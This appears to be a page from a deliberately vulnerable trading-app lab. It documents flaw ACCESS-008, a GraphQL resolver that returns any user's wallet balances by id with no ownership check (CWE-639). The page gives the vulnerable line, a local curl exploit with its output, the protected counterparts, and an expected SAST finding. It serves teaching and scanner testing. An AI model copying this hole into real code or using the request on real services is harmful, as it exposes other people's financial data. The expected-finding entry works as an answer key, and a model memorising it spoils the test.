<a id="access-008"></a>
# ACCESS-008 — `walletOf`: another user's balances by id

*Part of [`ACCESS` — authorization](README.md).*

<a id="access-008-agent"></a>
## ACCESS-008 — agent reference

- **Source:** `apps/trading/src/wallets/wallet-of.resolver.ts`
- **Operation:** GraphQL `walletOf(userId: ID!)`, a signed-in user.
- **Sink:** `@Args('userId', { type: () => ID }) userId: string`: the caller names any user, and the balances answer to the token alone.
- **Flow:** `args.userId` → the repository's where clause → that user's balances answered to the caller.
- **Counterparts:** `apps/trading/src/wallets/wallet.resolver.ts` (`wallet`: the caller's own balances, no `userId` argument), `apps/trading/src/wallets/wallets-by-user.resolver.ts` (`wallets(userId: ID!)`, `@Roles('ADMIN')`). `ledger`, in `apps/trading/src/wallets/ledger.resolver.ts`, takes the user from the token the same way.
- **Tests:** `apps/trading/test/scenarios/access.int-spec.ts`.
- **Expected finding:** CWE-639, SAST, on `apps/trading/src/wallets/wallet-of.resolver.ts`. A SAST tool must report a read whose user comes from the request and is never compared with the caller. A report on the protected counterparts for this CWE is a false positive.

<a id="access-008-student"></a>
## ACCESS-008 — student guide

A wallet belongs to one user. `walletOf` takes the user as an argument, as an administrator's lookup would, and never asks whether the caller is that user or an administrator. Knowing a user's id is the whole attack, and ids are in every order and every delivery the lab answers.

The line (`apps/trading/src/wallets/wallet-of.resolver.ts`):

```ts
// ACCESS-008 / CWE-639: the caller names any user, and the balances answer to the token alone
@Args('userId', { type: () => ID }) userId: string,
```

<a id="access-008-exploit"></a>
## ACCESS-008 — exploit lab

Run on 2026-11-27 against the service alone, on `127.0.0.1:4202`, through the HTTP/1.1 relay on `127.0.0.1:4212`. `$A` is Alice's token. `acc008.json` holds the variables `{"userId": "u-erin"}`.

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d @acc008.json   # userId "u-erin"
{"data":{"walletOf":[{"asset":"BTC","balance":"0.00000000"},{"asset":"DOGE","balance":"0.00000000"},
 {"asset":"ETH","balance":"0.00000000"},{"asset":"SOL","balance":"0.00000000"},
 {"asset":"USD","balance":"500.00"},{"asset":"XRP","balance":"0.00000000"}]}}
```

Alice gained Erin's six balances, her 500.00 dollars among them.

<a id="access-008-safe"></a>
## ACCESS-008 — vulnerable and protected

| | Operation | What it does with the same id |
| --- | --- | --- |
| Vulnerable | `walletOf(userId)` | Answers the balances of the user the id names, to whoever asks |
| Counterpart 1 | `wallet` (and `ledger`) | No `userId` argument exists on either: both answer the caller's own data (Alice's `10000.00`, her one deposit entry) |
| Counterpart 2 | `wallets(userId: ID!)` | `@Roles('ADMIN')`: the identical payload on a user's token is refused, `FORBIDDEN`, `This operation needs one of the roles ADMIN` |

**Scoped claim.** Each counterpart defeats this flaw for identical input: the id `u-erin` that reads Erin's balances through `walletOf` has no argument to travel through on the caller's own queries, and is refused by the roles guard on the administrator's lookup. The claim is not that an administrator's `wallets(userId)` is harmless; only that a user's token reads no other user's balances through them.

<a id="access-008-tests"></a>
## ACCESS-008 — tests

`apps/trading/test/scenarios/access.int-spec.ts`, describe `ACCESS-008 — walletOf: another user's balances by id`. One payload, `u-erin`, sent to the vulnerable operation and to each protected counterpart:

- **The exploit:** the payload reads Erin's six balances.
- **Counterpart 1:** the own-data counterparts have no `userId` argument to give: Alice's own.
- **Counterpart 2:** the admin counterpart refuses a user: `FORBIDDEN`.

The collection `postman/trading/vuln-nestjs.trading.postman_collection.json` carries the request `ACCESS-008 walletOf reads another user’s balances`.
